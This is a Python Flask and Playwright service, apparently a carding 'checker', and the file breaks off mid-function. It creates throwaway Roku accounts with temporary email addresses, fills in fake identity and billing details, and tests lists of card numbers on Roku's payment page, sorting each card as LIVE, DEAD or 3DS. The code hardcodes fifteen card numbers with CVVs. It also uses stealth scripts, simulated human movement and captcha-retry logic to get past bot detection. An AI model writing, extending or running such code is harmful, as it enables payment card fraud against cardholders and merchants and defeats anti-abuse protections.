import os
import re
import time
import base64
import logging
import threading
import random
import requests
from datetime import datetime
from flask import Flask, request, jsonify
from flask_cors import CORS
from playwright.sync_api import sync_playwright, TimeoutError as PlaywrightTimeout

# ========== CONFIGURACIÓN ==========
HEADLESS = os.environ.get('HEADLESS', 'false').lower() == 'true'
ROKU_SIGNUP_URL = os.environ.get(
    'ROKU_SIGNUP_URL',
    'https://my.roku.com/signup?next=https%3A%2F%2Fwww.roku.com%2F'
)
ROKU_PAYMENT_URL = 'https://my.roku.com/payment/account'
CAPTCHA_WAIT = int(os.environ.get('CAPTCHA_WAIT', '180'))
MAX_RETRIES_PER_CARD = int(os.environ.get('MAX_RETRIES_PER_CARD', '3'))
MAX_SIGNUP_RETRIES = int(os.environ.get('MAX_SIGNUP_RETRIES', '5'))

FIXED_NAME = "aa"
FIXED_LASTNAME = "aa"
FIXED_PASSWORD = "aaaaaaaa"
FIXED_BIRTH_MONTH_VALUE = '1'
FIXED_BIRTH_DAY_VALUE = '15'
FIXED_BIRTH_YEAR_VALUE = '1990'
FIXED_GENDER_VALUES = ['Male', 'M', 'm', 'male', 'Masculino', '1']

BILLING_ADDRESS = "Av. Reforma 123"
BILLING_CITY = "Ciudad de México"
BILLING_REGION = "CDMX"
BILLING_POSTAL = "06000"
BILLING_PHONE = "55" + "".join(random.choices("0123456789", k=8))
FIXED_CVV = "0000"

# Solo para /api/create-single y /api/create-batch (modo hardcoded)
CARD_INPUTS = [
    "5256784430016294|03|2030|538",
    "5256784430057793|03|2030|712",
    "5256784430073196|03|2030|465",
    "5256784430030097|03|2030|245",
    "5256784430038298|03|2030|445",
    "5256784430072495|03|2030|539",
    "5256784430021690|03|2030|237",
    "5256784430017490|03|2030|678",
    "5256784430038991|03|2030|952",
    "5256784430012590|03|2030|261",
    "5256784430089390|03|2030|425",
    "5256784430096494|03|2030|953",
    "5256784430097591|03|2030|348",
    "5256784430019595|03|2030|237",
    "5256784430003995|03|2030|258"
]

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

app = Flask(__name__)
CORS(app)

checking_status = {
    'active': False, 'processed': 0, 'success': 0, 'error': 0,
    'current': '', 'results': [], 'thread': None, 'stop_on_success': False
}


# =====================================================================
# CORREO TEMPORAL — Guerrilla Mail
# =====================================================================
class TempEmailGuerrilla:
    BASE = "https://api.guerrillamail.com/ajax.php"

    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
                          '(KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
            'Accept': 'application/json',
        })
        self.email = None
        self.sid_token = None

    def create(self):
        try:
            r = self.session.get(self.BASE, params={
                "f": "get_email_address", "ip": "127.0.0.1", "agent": "Mozilla/5.0"
            }, timeout=15)
            data = r.json()
            self.email = data.get("email_addr")
            self.sid_token = data.get("sid_token")
            if self.email and self.sid_token:
                logger.info(f"📧 Correo temporal: {self.email}")
                return self.email
        except Exception as e:
            logger.error(f"Error creando correo: {e}")
        return None


# =====================================================================
# CHECKER ROKU
# =====================================================================
class RokuSignupChecker:
    SLOW_MO_MS = 500
    PAUSE = 1.5
    PAYMENT_PAUSE = 2.5
    SELECT_TIMEOUT = 2000

    def __init__(self, headless=False):
        self.headless = headless
        self.url = ROKU_SIGNUP_URL

    def _stealth_js(self):
        return """
            Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
            Object.defineProperty(navigator, 'languages', { get: () => ['es-MX','es','en-US','en'] });
        """

    def _random_user_agent(self):
        return random.choice([
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
        ])

    def _cleanup(self, page, context, browser, playwright):
        try:
            if page: page.close()
        except: pass
        try:
            if context: context.close()
        except: pass
        try:
            if browser: browser.close()
        except: pass
        try:
            if playwright: playwright.stop()
        except: pass

    def _human_settle(self, page, seconds=10):
        logger.info(f"⏸️ Settle humano de {seconds}s...")
        try:
            vp = page.viewport_size or {'width': 1366, 'height': 768}
            page.mouse.move(
                random.randint(150, vp['width'] - 150),
                random.randint(150, vp['height'] - 150),
                steps=random.randint(10, 20)
            )
            time.sleep(0.8)
            page.mouse.wheel(0, random.randint(150, 350))
            time.sleep(1.0)
            page.mouse.move(
                random.randint(150, vp['width'] - 150),
                random.randint(150, vp['height'] - 150),
                steps=random.randint(8, 15)
            )
            time.sleep(0.8)
            page.mouse.wheel(0, -random.randint(50, 150))
            time.sleep(0.8)
            remaining = max(0, seconds - 4.2)
            if remaining > 0:
                time.sleep(remaining)
        except Exception as e:
            logger.debug(f"Settle: {e}")
            time.sleep(seconds)

    def _try_fill(self, page, candidates, value, field_name):
        for sel in candidates:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0:
                    continue
                loc.scroll_into_view_if_needed(timeout=2000)
                if not loc.is_visible() or not loc.is_editable():
                    continue
                try:
                    loc.evaluate("el => el.style.outline = '3px solid red'")
                except: pass
                loc.click()
                time.sleep(0.3)
                loc.fill("")
                time.sleep(0.2)
                loc.type(value, delay=80)
                time.sleep(0.3)
                if loc.input_value() == value:
                    logger.info(f"   ✅ {field_name} = '{value}'")
                    return True
            except Exception as e:
                logger.debug(f"   ✗ {field_name} con {sel}: {e}")
        logger.error(f"   ❌ NO se pudo rellenar {field_name}")
        return False

    def _fill_mui_input(self, page, selector_candidates, value, field_name):
        value_digits = re.sub(r'\D', '', value)
        is_numeric = len(value_digits) >= 6

        for sel in selector_candidates:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0:
                    continue
                loc.scroll_into_view_if_needed(timeout=2000)
                if not loc.is_visible():
                    continue
                try:
                    loc.evaluate("el => el.style.outline = '3px solid lime'")
                except: pass
                loc.click()
                time.sleep(0.2)
                loc.fill("", timeout=3000)
                time.sleep(0.15)
                loc.fill(value, timeout=3000)
                time.sleep(0.5)

                current = loc.input_value()
                current_digits = re.sub(r'\D', '', current)
                match = (current_digits == value_digits) if is_numeric else (current == value)
                if match:
                    logger.info(f"      ✅ {field_name} = '{current}'")
                    return True

                loc.fill("", timeout=3000)
                time.sleep(0.1)
                loc.type(value, delay=40)
                time.sleep(0.5)
                current = loc.input_value()
                current_digits = re.sub(r'\D', '', current)
                match = (current_digits == value_digits) if is_numeric else (current == value)
                if match:
                    logger.info(f"      ✅ {field_name} = '{current}' (type)")
                    return True
            except Exception as e:
                logger.debug(f"      ✗ {field_name} con {sel}: {e}")
        logger.error(f"      ❌ NO se pudo rellenar {field_name}")
        return False

    def _replace_card_number(self, page, card_number):
        expected_digits = re.sub(r'\D', '', card_number)
        for sel in [
            'input#roku-pay-card-form-number',
            'input[data-cy="roku-pay-card-form-number-input"]',
            'input[name="cc_number"]',
            'input[autocomplete="cc-number"]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                loc.dblclick()
                time.sleep(0.4)
                page.keyboard.press("Backspace")
                time.sleep(0.3)
                if loc.input_value():
                    loc.fill("")
                    time.sleep(0.2)
                loc.type(card_number, delay=50)
                time.sleep(0.5)
                current_digits = re.sub(r'\D', '', loc.input_value())
                if current_digits == expected_digits:
                    logger.info(f"      ✅ Número reemplazado = '{loc.input_value()}'")
                    return True
            except Exception as e:
                logger.debug(f"      ✗ replace número: {e}")
        return False

    def _fill_card_number_smart(self, page, card_number):
        for sel in [
            'input#roku-pay-card-form-number',
            'input[data-cy="roku-pay-card-form-number-input"]',
            'input[name="cc_number"]',
            'input[autocomplete="cc-number"]',
        ]:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                current = loc.input_value() or ""
                current_digits = re.sub(r'\D', '', current)
                if len(current_digits) >= 13:
                    return self._replace_card_number(page, card_number)
                else:
                    return self._fill_mui_input(page, [sel], card_number, "Número tarjeta")
            except:
                continue
        return False

    def _ensure_address_filled(self, page):
        logger.info("   📝 Verificando dirección...")
        fields = [
            (['input#roku-pay-billing-address-line1',
              'input[data-cy="roku-pay-billing-address-line1-input"]',
              'input[name="line1"]'], BILLING_ADDRESS, "Dirección", True),
            (['input#roku-pay-billing-address-city',
              'input[data-cy="roku-pay-billing-address-city-input"]',
              'input[name="city"]'], BILLING_CITY, "Ciudad", False),
            (['input#roku-pay-billing-address-state',
              'input[data-cy="roku-pay-billing-address-state-input"]',
              'input[name="state"]'], BILLING_REGION, "Región", False),
            (['input#roku-pay-billing-address-postalCode',
              'input[data-cy="roku-pay-billing-address-postalCode-input"]',
              'input[name="postal_code"]'], BILLING_POSTAL, "Código Postal", False),
            (['input#roku-pay-billing-address-phone',
              'input[data-cy="roku-pay-billing-address-phone-input"]',
              'input[name="telephone"]'], BILLING_PHONE, "Teléfono", False),
        ]
        for selectors, value, name, is_address in fields:
            filled = False
            for sel in selectors:
                try:
                    loc = page.locator(sel).first
                    if loc.count() > 0 and loc.is_visible():
                        current = loc.input_value()
                        if current and current.strip():
                            filled = True
                            break
                except: continue
            if not filled:
                self._fill_mui_input(page, selectors, value, name)
                if is_address:
                    try:
                        page.keyboard.press("Escape")
                        time.sleep(0.3)
                    except: pass
                time.sleep(0.3)

    def _close_modal_x(self, page):
        try:
            btn = page.locator('button:has(svg path[d*="M4.565 4.146"])').first
            if btn.count() > 0 and btn.is_visible():
                btn.click()
                time.sleep(2)
                return True
        except: pass
        for sel in ['button[aria-label*="close" i]', 'button[aria-label*="cerrar" i]']:
            try:
                btn = page.locator(sel).first
                if btn.count() > 0 and btn.is_visible():
                    btn.click()
                    time.sleep(2)
                    return True
            except: continue
        try:
            page.keyboard.press("Escape")
            time.sleep(1.5)
            return True
        except: pass
        return False

    def _modal_is_open(self, page):
        try:
            loc = page.locator('input#roku-pay-card-form-number').first
            return loc.count() > 0 and loc.is_visible()
        except:
            return False

    def _open_card_panel_normal(self, page):
        try:
            option = page.locator('p:has-text("Tarjeta de crédito o débito")').first
            if option.count() > 0 and option.is_visible():
                option.click()
                logger.info("   ✅ Panel abierto")
                return True
        except: pass
        try:
            page.locator('text=Tarjeta de crédito').first.click(timeout=3000)
            logger.info("   ✅ Panel abierto (fallback)")
            return True
        except: pass
        return False

    def _click_replace_payment_method(self, page):
        time.sleep(2)
        replace_clicked = False
        try:
            link = page.locator('[data-cy="roku-pay-mop-card-replace-link"]').first
            if link.count() > 0 and link.is_visible():
                link.click()
                replace_clicked = True
        except: pass
        if not replace_clicked:
            try:
                link = page.get_by_text('Reemplazar el método de pago').first
                if link.count() > 0 and link.is_visible():
                    link.click()
                    replace_clicked = True
            except: pass
        if not replace_clicked:
            return self._open_card_panel_normal(page)
        time.sleep(2.5)
        return self._open_card_panel_normal(page)

    def _reload_and_reopen_panel(self, page, has_live):
        try:
            page.goto(ROKU_PAYMENT_URL, wait_until='networkidle', timeout=60000)
        except PlaywrightTimeout:
            pass
        time.sleep(self.PAYMENT_PAUSE * 2)
        if self._modal_is_open(page):
            self._close_modal_x(page)
            time.sleep(2)
        if has_live:
            return self._click_replace_payment_method(page)
        else:
            return self._open_card_panel_normal(page)

    # 🔥 DETECCIÓN CON 3DS
    def _detect_payment_result(self, page, card_last4, timeout=25):
        logger.info(f"   ⏳ Esperando resultado para ****{card_last4} (máx {timeout}s)...")
        time.sleep(3)

        start = time.time()
        while time.time() - start < timeout:
            try:
                # 🛡️ 3DS: popup nuevo
                try:
                    if len(page.context.pages) > 1:
                        logger.info(f"   🛡️ Popup detectado → 3DS")
                        return '3DS'
                except: pass

                # 🛡️ 3DS: iframe de challenge
                try:
                    for frame in page.frames:
                        fu = frame.url.lower()
                        if any(k in fu for k in ['challenge', '3dsecure', 'cardinal', 'centinel', 'acs.']):
                            logger.info(f"   🛡️ 3DS detectado (frame): {fu[:80]}")
                            return '3DS'
                except: pass

                content_lower = page.content().lower()
                content_raw = page.content()

                # 🛡️ 3DS: texto
                if any(k in content_lower for k in [
                    '3d secure', 'authentication required', 'verify your identity',
                    'verificación de seguridad', 'challenge required', 'autenticación de tarjeta'
                ]):
                    logger.info(f"   🛡️ 3DS detectado (texto)")
                    return '3DS'

                # ERROR TEMP
                if 'se produjo un error' in content_lower:
                    logger.warning(f"   ⚠️ 'Se produjo un error' para ****{card_last4} → reintentando")
                    return 'ERROR_TEMP'

                # DEAD
                if 'no se puede validar' in content_lower or 'comprueba los datos' in content_lower:
                    logger.info(f"   ❌ DEAD detectado para ****{card_last4}")
                    return 'DEAD'

                # LIVE: modal verde
                if ('se guardó tu método de pago' in content_lower or
                        'se guardo tu metodo de pago' in content_lower):
                    logger.info(f"   ✅ Modal verde → LIVE ****{card_last4}")
                    time.sleep(1.5)
                    content_check = page.content().lower()
                    if 'se produjo un error' in content_check:
                        return 'ERROR_TEMP'
                    if 'no se puede validar' in content_check:
                        return 'DEAD'
                    return 'LIVE'

                # LIVE: tarjeta listada
                card_pattern = rf'[•●○▪▫◾◽*]{{2,}}\s*{re.escape(card_last4)}\b'
                if re.search(card_pattern, content_raw):
                    logger.info(f"   ✅ Tarjeta ****{card_last4} listada → LIVE")
                    time.sleep(1.5)
                    content_check = page.content().lower()
                    if 'se produjo un error' in content_check:
                        return 'ERROR_TEMP'
                    if 'no se puede validar' in content_check:
                        return 'DEAD'
                    return 'LIVE'

            except Exception as e:
                logger.debug(f"      ✗ detect: {e}")
            time.sleep(1)

        logger.warning(f"   ⚠️ UNKNOWN para ****{card_last4}")
        return 'UNKNOWN'

    def _click_save_button(self, page):
        for btn_sel in [
            'button[data-cy*="submit" i]',
            'button[data-cy*="save" i]',
            'button[type="submit"]',
        ]:
            try:
                btn = page.locator(btn_sel).first
                if btn.count() > 0 and btn.is_visible():
                    btn.click()
                    return True
            except: continue
        for btn_text in ['Guardar', 'Continuar', 'Save', 'Agregar', 'Añadir', 'Submit']:
            try:
                btn = page.get_by_role("button", name=re.compile(btn_text, re.IGNORECASE))
                if btn.count() > 0 and btn.first.is_visible():
                    btn.first.click()
                    return True
            except: continue
        return False

    def _select_option_safe(self, select_loc, preferred_values, preferred_labels, field_name):
        if select_loc.count() == 0:
            return False
        try:
            options = select_loc.evaluate(
                "el => Array.from(el.options).map(o => ({v: o.value, t: o.text}))"
            )
        except:
            options = []
        for v in preferred_values:
            try:
                select_loc.select_option(value=v, timeout=self.SELECT_TIMEOUT)
                logger.info(f"   ✅ {field_name} = '{v}'")
                return True
            except: pass
        for lbl in preferred_labels:
            try:
                select_loc.select_option(label=lbl, timeout=self.SELECT_TIMEOUT)
                logger.info(f"   ✅ {field_name} = '{lbl}'")
                return True
            except: pass
        for i, opt in enumerate(options):
            v = opt.get('v', '')
            if v and v not in ('', 'default', '-1'):
                try:
                    select_loc.select_option(index=i, timeout=self.SELECT_TIMEOUT)
                    return True
                except: continue
        return False

    def _detect_captcha_real(self, page):
        captcha_keywords = [
            'verifica que eres humano', 'verificar que eres humano',
            'verify you are human', 'soy humano', "i'm human",
            'i am human', 'no soy un robot', 'presiona y mantén',
            'press and hold', 'completa el captcha',
            'complete the captcha', 'resuelve el captcha',
        ]
        for kw in captcha_keywords:
            try:
                loc = page.get_by_text(re.compile(kw, re.IGNORECASE))
                count = loc.count()
                for i in range(count):
                    try:
                        if loc.nth(i).is_visible(timeout=300):
                            logger.warning(f"🚨 Captcha REAL: '{kw}'")
                            return True
                    except: continue
            except: pass
        return False

    def _fill_registration(self, page, email):
        page.wait_for_selector('input', timeout=30000)
        time.sleep(self.PAUSE * 2)

        self._try_fill(page, ['input[type="email"]', 'input#email'], email, "EMAIL")
        time.sleep(self.PAUSE)
        self._try_fill(page, ['input#firstname'], FIXED_NAME, "NOMBRE")
        time.sleep(self.PAUSE * 0.5)
        self._try_fill(page, ['input#lastname'], FIXED_LASTNAME, "APELLIDO")
        time.sleep(self.PAUSE * 0.5)
        self._try_fill(page, ['input#password'], FIXED_PASSWORD, "PASSWORD")
        time.sleep(self.PAUSE * 0.5)

        self._select_option_safe(page.locator('select#birthMonth').first,
                                 [FIXED_BIRTH_MONTH_VALUE, '01'], ['Enero'], 'birthMonth')
        time.sleep(0.3)
        self._select_option_safe(page.locator('select#birthDay').first,
                                 [FIXED_BIRTH_DAY_VALUE, '15'], ['15'], 'birthDay')
        time.sleep(0.3)
        self._select_option_safe(page.locator('select#birthYear').first,
                                 [FIXED_BIRTH_YEAR_VALUE, '1990'], ['1990'], 'birthYear')
        time.sleep(self.PAUSE * 0.5)

        self._select_option_safe(page.locator('select#gender').first,
                                 FIXED_GENDER_VALUES, ['Masculino', 'Male', 'M'], 'gender')
        time.sleep(self.PAUSE * 0.5)

        for cb_id in ['ageAgreement', 'termsAndConditionsAgreement',
                      'latamPrivacyAgreement', 'newsLetterAgreement']:
            loc = page.locator(f'input#{cb_id}').first
            if loc.count() > 0:
                try:
                    loc.check(force=True, timeout=3000)
                except: pass
                time.sleep(0.3)
        time.sleep(self.PAUSE)

    # 🔥 NUEVO: FLUJO PARA /api/check-card (una sola tarjeta desde el frontend)
    def check_single_card(self, card_string, amount_str):
        parts = card_string.strip().split('|')
        if len(parts) < 4:
            return {'success': False, 'status': 'ERROR', 'message': 'Formato inválido',
                    'original_status': '⚠️ Error', 'response': {}}

        card_last4 = parts[0][-4:] if len(parts[0]) >= 4 else '????'
        try:
            amount = int(float(amount_str)) if amount_str else 50
        except:
            amount = 50

        for signup_attempt in range(1, MAX_SIGNUP_RETRIES + 1):
            logger.info(f"═══ [check-card] Intento {signup_attempt}/{MAX_SIGNUP_RETRIES} ****{card_last4} ═══")

            email_client = TempEmailGuerrilla()
            email = email_client.create()
            if not email:
                time.sleep(3)
                continue

            playwright = browser = context = page = None
            try:
                playwright = sync_playwright().start()
                browser = playwright.chromium.launch(
                    headless=self.headless,
                    slow_mo=self.SLOW_MO_MS,
                    args=['--no-sandbox', '--disable-setuid-sandbox',
                          '--disable-blink-features=AutomationControlled']
                )
                context = browser.new_context(
                    user_agent=self._random_user_agent(),
                    viewport={'width': 1366, 'height': 768},
                    locale='es-MX'
                )
                context.add_init_script(self._stealth_js())
                page = context.new_page()

                # Signup
                page.goto(self.url, wait_until='domcontentloaded', timeout=60000)
                time.sleep(self.PAUSE * 2)
                self._fill_registration(page, email)

                url_before = page.url
                btn = page.get_by_role("button", name=re.compile(r"Continuar", re.IGNORECASE))
                if btn.count() > 0:
                    btn.first.click()

                url_changed = False
                try:
                    page.wait_for_url(lambda url: url != url_before, timeout=30000, wait_until="domcontentloaded")
                    url_changed = True
                    logger.info(f"📍 URL cambió a: {page.url}")
                except PlaywrightTimeout:
                    logger.warning(f"⚠️ URL sin cambio. Actual: {page.url}")

                if not url_changed or self._detect_captcha_real(page):
                    logger.warning(f"[check-card] Intento {signup_attempt}: captcha o URL sin cambio → reintentando")
                    self._cleanup(page, context, browser, playwright)
                    time.sleep(random.uniform(5, 10))
                    continue

                self._human_settle(page, seconds=10)

                # Payment
                try:
                    page.goto(ROKU_PAYMENT_URL, wait_until="networkidle", timeout=60000)
                except PlaywrightTimeout:
                    pass
                self._human_settle(page, seconds=5)

                if not self._open_card_panel_normal(page):
                    self._cleanup(page, context, browser, playwright)
                    return {'success': False, 'status': 'ERROR',
                            'original_status': '⚠️ Error', 'message': 'No se pudo abrir panel',
                            'response': {}}

                time.sleep(self.PAYMENT_PAUSE * 2)

                final_status = 'ERROR'
                for attempt in range(1, MAX_RETRIES_PER_CARD + 1):
                    if attempt > 1:
                        logger.info(f"  [check-card] Reintento {attempt}/{MAX_RETRIES_PER_CARD}")
                        self._reload_and_reopen_panel(page, False)
                        time.sleep(self.PAYMENT_PAUSE * 2)

                    if not self._fill_card_number_smart(page, parts[0]):
                        continue

                    exp_date = f"{parts[1]}/{parts[2]}"
                    self._fill_mui_input(page, [
                        'input#roku-pay-card-form-expiration',
                        'input[data-cy="roku-pay-card-form-expiration-input"]',
                        'input[name="cc_exp"]',
                        'input[autocomplete="cc-exp"]',
                    ], exp_date, "Fecha exp")

                    self._fill_mui_input(page, [
                        'input#roku-pay-card-form-cvv',
                        'input[data-cy="roku-pay-card-form-cvv-input"]',
                        'input[name="cc_cvv"]',
                        'input[autocomplete="cc-csc"]',
                    ], FIXED_CVV, "CVV")

                    self._ensure_address_filled(page)

                    if not self._click_save_button(page):
                        continue

                    result = self._detect_payment_result(page, card_last4, timeout=25)
                    if result == 'ERROR_TEMP':
                        if self._modal_is_open(page):
                            self._close_modal_x(page)
                            time.sleep(1)
                        continue

                    final_status = result
                    break

                # Screenshot
                screenshot_b64 = None
                try:
                    ss = page.screenshot(full_page=True)
                    screenshot_b64 = base64.b64encode(ss).decode()
                    logger.info(f"📸 Screenshot capturado ({len(screenshot_b64)} chars)")
                except Exception as e:
                    logger.warning(f"⚠️ No se pudo capturar screenshot: {e}")

                self._cleanup(page, context, browser, playwright)

                status_map = {
                    'LIVE': ('LIVE', '✅ Tarjeta aprobada', 'Cuenta creada + tarjeta aprobada'),
                    'DEAD': ('DEAD', '❌ Tarjeta declinada', 'Tarjeta rechazada'),
                    '3DS': ('3DS', '🛡️ 3D Secure requerido', 'Requiere autenticación 3DS'),
                }
                mapped = status_map.get(final_status,
                    ('ERROR', '⚠️ Error', f'No se determinó resultado ({final_status})'))

                return {
                    'success': final_status in ('LIVE', 'DEAD', '3DS'),
                    'status': mapped[0],
                    'original_status': mapped[1],
                    'message': mapped[2],
                    'card': f"****{card_last4}",
                    'gate': 'Roku',
                    'amount': amount,
                    'email': email,
                    'signup_attempts': signup_attempt,
                    'response': {
                        'screenshot': screenshot_b64,
                        'captcha_solved': None
                    }
                }

            except Exception as e:
                logger.error(f"[check-card] Excepción intento {signup_attempt}: {e}")
                try: self._cleanup(page, context, browser, playwright)
                except: pass
                continue

        return {
            'success': False,
            'status': 'ERROR',
            'original_status': '⚠️ Error',
            'message': f'Falló tras {MAX_SIGNUP_RETRIES} intentos de signup',
            'response': {}
        }

    # ========== FLUJO CREATE_ACCOUNT (para /api/create-single/batch) ==========
    def _process_payment(self, page, cards=None):
        if cards is None:
            cards = CARD_INPUTS
        PP = self.PAYMENT_PAUSE

        logger.info("💰 Iniciando flujo de pago...")
        try:
            page.goto(ROKU_PAYMENT_URL, wait_until="networkidle", timeout=60000)
        except PlaywrightTimeout:
            pass
        self._human_settle(page, seconds=5)

        if self._detect_captcha_real(page):
            logger.warning("🚨 Captcha en payment, esperando...")
            start = time.time()
            while time.time() - start < CAPTCHA_WAIT:
                time.sleep(2)
                if not self._detect_captcha_real(page):
                    break

        if not self._open_card_panel_normal(page):
            return False

        time.sleep(PP * 2)

        has_live_assigned = False
        last_exp_date = None
        results = []

        for idx, card_line in enumerate(cards):
            parts = card_line.split('|')
            if len(parts) < 4:
                continue
            card_number = parts[0]
            exp_month = parts[1]
            exp_year = parts[2]
            if len(exp_year) == 3:
                exp_year = "2030"
            exp_date = f"{exp_month}/{exp_year}"
            card_last4 = card_number[-4:]

            logger.info(f"   💳 Tarjeta {idx+1}/{len(cards)}: ****{card_last4}")

            final_result = 'UNKNOWN'
            for attempt in range(1, MAX_RETRIES_PER_CARD + 1):
                try:
                    if attempt > 1:
                        self._reload_and_reopen_panel(page, has_live_assigned)
                        time.sleep(PP * 2)
                    elif idx > 0:
                        if self._modal_is_open(page):
                            self._close_modal_x(page)
                            time.sleep(2)
                        if has_live_assigned:
                            self._click_replace_payment_method(page)
                        else:
                            self._open_card_panel_normal(page)
                        time.sleep(PP * 2)

                    if not self._fill_card_number_smart(page, card_number):
                        continue

                    if idx == 0 or exp_date != last_exp_date:
                        if self._fill_mui_input(page, [
                            'input#roku-pay-card-form-expiration',
                            'input[data-cy="roku-pay-card-form-expiration-input"]',
                            'input[name="cc_exp"]',
                            'input[autocomplete="cc-exp"]',
                        ], exp_date, "Fecha exp"):
                            last_exp_date = exp_date

                    self._fill_mui_input(page, [
                        'input#roku-pay-card-form-cvv',
                        'input[data-cy="roku-pay-card-form-cvv-input"]',
                        'input[name="cc_cvv"]',
                        'input[autocomplete="cc-csc"]',
                    ], FIXED_CVV, "CVV")

                    self._ensure_address_filled(page)

                    if not self._click_save_button(page):
                        continue

                    result = self._detect_payment_result(page, card_last4, timeout=25)

                    if result == 'ERROR_TEMP':
                        if self._modal_is_open(page):
                            self._close_modal_x(page)
                            time.sleep(1)
                        continue

                    if result == 'LIVE':
                        has_live_assigned = True
                        final_result = 'LIVE'
                    elif result == 'DEAD':
                        self._close_modal_x(page)
                        final_result = 'DEAD'
                    elif result == '3DS':
                        self._close_modal_x(page)
                        final_result = '3DS'
                    else:
                        self._close_modal_x(page)
                        final_result = 'UNKNOWN'
                    break

                except Exception as e:
                    logger.error(f"      ❌ Error intento {attempt}: {e}")
                    try: self._close_modal_x(page)
                    except: pass
                    continue

            results.append({'card': f"****{card_last4}", 'status': final_result})
            time.sleep(PP)

        logger.info("=" * 60)
        logger.info("💰 Pago finalizado. Resumen:")
        for r in results:
            logger.info(f"   {r['card']} → {r['status']}")
        logger.info("=" * 60)
        return True

    def create_account(self, cards=None):
        if cards is None:
            cards = CARD_INPUTS

        for signup_attempt in range(1, MAX_SIGNUP_RETRIES + 1):
            logger.info(f"═══ Intento de registro {signup_attempt}/{MAX_SIGNUP_RETRIES} ═══")
            email_client = TempEmailGuerrilla()
            email = email_client.create()
            if not email:
                time.sleep(3)
                continue

            playwright = browser = context = page = None
            try:
                playwright = sync_playwright().start()
                browser = playwright.chromium.launch(
                    headless=self.headless, slow_mo=self.SLOW_MO_MS,
                    args=['--no-sandbox', '--disable-setuid-sandbox',
                          '--disable-blink-features=AutomationControlled']
                )
                context = browser.new_context(
                    user_agent=self._random_user_agent(),
                    viewport={'width': 1366, 'height': 768}, locale='es-MX'
                )
                context.add_init_script(self._stealth_js())
                page = context.new_page()

                page.goto(self.url, wait_until='domcontentloaded', timeout=60000)
                time.sleep(self.PAUSE * 2)
                self._fill_registration(page, email)

                url_before = page.url
                btn = page.get_by_role("button", name=re.compile(r"Continuar", re.IGNORECASE))
                if btn.count() > 0:
                    btn.first.click()

                url_changed = False
                try:
                    page.wait_for_url(lambda url: url != url_before, timeout=30000, wait_until="domcontentloaded")
                    url_changed = True
                except PlaywrightTimeout:
                    pass

                if url_changed and not self._detect_captcha_real(page):
                    self._human_settle(page, seconds=10)
                    ok = self._process_payment(page, cards)
                    self._cleanup(page, context, browser, playwright)
                    return {
                        'success': ok, 'status': 'SUCCESS' if ok else 'ERROR',
                        'message': f'Registro OK (intento {signup_attempt})',
                        'email': email, 'signup_attempts': signup_attempt,
                        'timestamp': datetime.now().isoformat()
                    }

                self._cleanup(page, context, browser, playwright)
                time.sleep(random.uniform(5, 10))

            except Exception as e:
                logger.error(f"❌ Excepción intento {signup_attempt}: {e}")
                try: self._cleanup(page, context, browser, playwright)
                except: pass

        return {
            'success': False, 'status': 'ERROR',
            'message': f'Falló tras {MAX_SIGNUP_RETRIES} intentos',
            'email': None, 'signup_attempts': MAX_SIGNUP_RETRIES,
            'timestamp': datetime.now().isoformat()
        }


# ================================================================
# WORKER (batch)
# ================================================================
def process_batch_worker(quantity, stop_on_success):
    global checking_status
    checker = RokuSignupChecker(headless=HEADLESS)
    for i in range(quantity):
        if not checking_status['active']:
            break
        checking_status['current'] = f"Cuenta {i+1}/{quantity}"
        logger.info(f"=== Procesando {i+1}/{quantity} ===")
        result = checker.create_account()
        item = {
            'id': i + 1, 'email': result.get('email', ''),
            'status': result.get('status', 'ERROR'),
            'message': result.get('message', ''),
            'success': result.get('success', False),
            'signup_attempts': result.get('signup_attempts', 0),
            'timestamp': datetime.now().isoformat(),
        }
        checking_status['results'].append(item)
        checking_status['processed'] += 1
        if result.get('status') == 'SUCCESS':
            checking_status['success'] += 1
            if stop_on_success:
                checking_status['active'] = False
                break
        else:
            checking_status['error'] += 1
        time.sleep(random.uniform(5, 10))
    checking_status['active'] = False


# ================================================================
# ENDPOINTS
# ================================================================
@app.route('/')
def index():
    return jsonify({
        "status": "online", "service": "Roku Creator + Payment", "version": "2.9",
        "endpoints": {
            "check_card": "/api/check-card (POST) ← FRONTEND",
            "create_single": "/api/create-single (POST)",
            "create_batch": "/api/create-batch (POST)",
            "status": "/api/status", "results": "/api/results"
        }
    })


@app.route('/api/health', methods=['GET'])
def health_check():
    return jsonify({'status': 'online', 'version': '2.9',
                    'timestamp': datetime.now().isoformat()})


@app.route('/api/status', methods=['GET'])
def get_status():
    return jsonify({
        'active': checking_status['active'],
        'processed': checking_status['processed'],
        'success': checking_status['success'],
        'error': checking_status['error'],
        'current': checking_status['current'],
        'total': len(checking_status['results'])
    })


# 🔥 NUEVO ENDPOINT para el frontend
@app.route('/api/check-card', methods=['POST'])
def check_card():
    data = request.json or {}
    card = (data.get('card') or '').strip()
    amount = data.get('amount', '50')

    if not card or '|' not in card:
        return jsonify({
            'success': False, 'status': 'ERROR',
            'original_status': '⚠️ Error',
            'message': 'Formato de tarjeta inválido',
            'response': {}
        }), 400

    parts = card.split('|')
    if len(parts) < 4:
        return jsonify({
            'success': False, 'status': 'ERROR',
            'original_status': '⚠️ Error',
            'message': 'Formato inválido (debe ser num|MM|YYYY|CVV)',
            'response': {}
        }), 400

    logger.info(f"🌐 [check-card] Recibida tarjeta ****{parts[0][-4:]}")

    try:
        checker = RokuSignupChecker(headless=HEADLESS)
        result = checker.check_single_card(card, amount)
        return jsonify(result)
    except Exception as e:
        logger.error(f"❌ [check-card] Excepción: {e}")
        return jsonify({
            'success': False, 'status': 'ERROR',
            'original_status': '⚠️ Error',
            'message': f'Excepción: {str(e)[:200]}',
            'response': {}
        }), 500


@app.route('/api/test-browser', methods=['GET'])
def test_browser():
